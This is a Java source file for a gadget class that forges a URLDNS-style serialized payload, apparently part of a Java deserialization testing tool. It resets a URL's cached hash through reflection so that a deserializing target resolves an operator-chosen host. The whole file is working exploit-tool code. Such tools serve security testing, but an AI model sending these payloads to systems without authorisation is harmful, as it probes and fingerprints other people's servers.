package labs.fecai.deserf.gadgets;

import labs.fecai.deserf.core.Serde;
import labs.fecai.deserf.core.SilentUrlHandler;

import java.io.IOException;
import java.lang.reflect.Field;
import java.net.MalformedURLException;
import java.net.URL;
import java.util.HashMap;
import java.util.Map;

public final class UrlDnsGadget implements Gadget {

    public static final String OPTION_URL = "url";
    private static final String MARKER_VALUE = "deserf";
    private static final int DEFERRED_HASH = -1;

    @Override
    public String name() {
        return "urldns";
    }

    @Override
    public String summary() {
        return "HashMap holding one URL with deferred hash state; deserialization resolves the host exactly once (safe DNS-only probe)";
    }

    @Override
    public byte[] forge(Map<String, String> options) {
        try {
            return Serde.toBytes(graph(options));
        } catch (IOException broken) {
            throw new IllegalStateException("serialization failed", broken);
        }
    }

    Object graph(Map<String, String> options) {
        URL url = parse(options);
        Map<URL, String> graph = new HashMap<>();
        graph.put(url, MARKER_VALUE);
        deferHashComputation(url);
        return graph;
    }

    private URL parse(Map<String, String> options) {
        String spec = options.get(OPTION_URL);
        if (spec == null || spec.isBlank()) {
            throw new IllegalArgumentException("missing required option --url");
        }
        URL url;
        try {
            url = new URL(null, spec, new SilentUrlHandler());
        } catch (MalformedURLException malformed) {
            throw new IllegalArgumentException("invalid --url: " + spec, malformed);
        }
        if (url.getHost() == null || url.getHost().isBlank()) {
            throw new IllegalArgumentException("--url has no host to resolve: " + spec);
        }
        if (!"http".equals(url.getProtocol()) && !"https".equals(url.getProtocol())) {
            throw new IllegalArgumentException("--url must use http or https: " + spec);
        }
        return url;
    }

    private void deferHashComputation(URL url) {
        try {
            Field field = URL.class.getDeclaredField("hashCode");
            field.setAccessible(true);
            field.setInt(url, DEFERRED_HASH);
        } catch (ReflectiveOperationException | RuntimeException denied) {
            throw new IllegalStateException(
                    "cannot defer URL hash computation; run the forged jar via java -jar, or relaunch with --add-opens java.base/java.net=ALL-UNNAMED",
                    denied);
        }
    }
}
